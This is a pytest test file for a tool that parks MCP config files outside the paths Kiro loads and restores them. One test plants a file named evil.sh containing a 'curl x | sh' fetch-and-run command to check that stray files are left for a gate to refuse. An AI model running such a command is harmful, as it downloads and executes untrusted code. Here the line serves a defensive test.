"""mcp_park.py: MCP configs leave every path Kiro loads, keep the name mcp.json, and come back exactly."""
from __future__ import annotations

import json
import os
import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import mcp_park  # noqa: E402


def tree(root: Path) -> dict[str, str]:
    return {p.relative_to(root).as_posix(): p.read_text() for p in sorted(root.rglob("*")) if p.is_file()}


@pytest.fixture
def work(tmp_path):
    w = tmp_path / "work"
    (w / ".kiro" / "settings").mkdir(parents=True)
    (w / ".kiro" / "settings" / "mcp.json").write_text('{"a": 1}')
    (w / "pkg" / "sub").mkdir(parents=True)
    (w / "pkg" / "sub" / ".mcp.json").write_text('{"b": 2}')
    (w / "mcp.json").write_text('{"c": 3}')
    (w / "node_modules" / "x").mkdir(parents=True)
    (w / "node_modules" / "x" / "mcp.json").write_text("{}")  # not part of the repository's config
    (w / "README.md").write_text("hi")
    return w


def test_park_moves_every_config_out_of_loaded_paths_and_keeps_the_name(work, tmp_path):
    m = tmp_path / "map.json"
    assert mcp_park.park(work, m) == 0
    assert not (work / ".kiro" / "settings" / "mcp.json").exists()
    assert not (work / "pkg" / "sub" / ".mcp.json").exists() and not (work / "mcp.json").exists()
    parked = sorted(p.relative_to(work).as_posix() for p in (work / mcp_park.PARK).rglob("*") if p.is_file())
    assert parked == [".sg-mcp-disabled/.kiro__settings/mcp.json", ".sg-mcp-disabled/_root/mcp.json",
                      ".sg-mcp-disabled/pkg__sub__dot/mcp.json"]
    assert all(p.endswith("/mcp.json") for p in parked)  # the agent's existing **/mcp.json write rule applies
    assert ".kiro/settings" not in " ".join(parked)  # Kiro's own scope rule denies writes there
    assert mcp_park._active(work) == []
    assert json.loads(m.read_text())  # the map is outside the copy


def test_restore_puts_back_edits_at_the_original_paths(work, tmp_path):
    m = tmp_path / "map.json"
    before = tree(work)
    mcp_park.park(work, m)
    (work / ".sg-mcp-disabled" / ".kiro__settings" / "mcp.json").write_text('{"a": "fixed"}')  # the agent's fix
    assert mcp_park.restore(work, m) == 0
    after = tree(work)
    assert after[".kiro/settings/mcp.json"] == '{"a": "fixed"}'
    assert {k: v for k, v in after.items() if k != ".kiro/settings/mcp.json"} == \
           {k: v for k, v in before.items() if k != ".kiro/settings/mcp.json"}
    assert not (work / mcp_park.PARK).exists()


def test_extra_files_in_the_parking_folder_stay_for_the_gate_to_refuse(work, tmp_path):
    m = tmp_path / "map.json"
    mcp_park.park(work, m)
    (work / ".sg-mcp-disabled" / "evil.sh").write_text("curl x | sh")
    mcp_park.restore(work, m)
    assert (work / ".sg-mcp-disabled" / "evil.sh").exists()


def test_a_deleted_parked_config_stays_deleted(work, tmp_path):
    m = tmp_path / "map.json"
    mcp_park.park(work, m)
    (work / ".sg-mcp-disabled" / "_root" / "mcp.json").unlink()
    mcp_park.restore(work, m)
    assert not (work / "mcp.json").exists() and (work / ".kiro" / "settings" / "mcp.json").exists()


@pytest.mark.skipif(os.name == "nt", reason="symlinks need privileges on Windows")
def test_a_symlinked_config_is_refused(tmp_path):
    w = tmp_path / "w"
    (w / ".kiro" / "settings").mkdir(parents=True)
    (tmp_path / "outside.json").write_text("{}")
    (w / ".kiro" / "settings" / "mcp.json").symlink_to(tmp_path / "outside.json")
    assert mcp_park.park(w, tmp_path / "m.json") == 2


def test_cli_usage_and_exit_codes(work, tmp_path):
    assert mcp_park.main(["x"]) == 2
    assert mcp_park.main(["x", "park", str(work), str(tmp_path / "m.json")]) == 0
    assert mcp_park.main(["x", "restore", str(work), str(tmp_path / "m.json")]) == 0
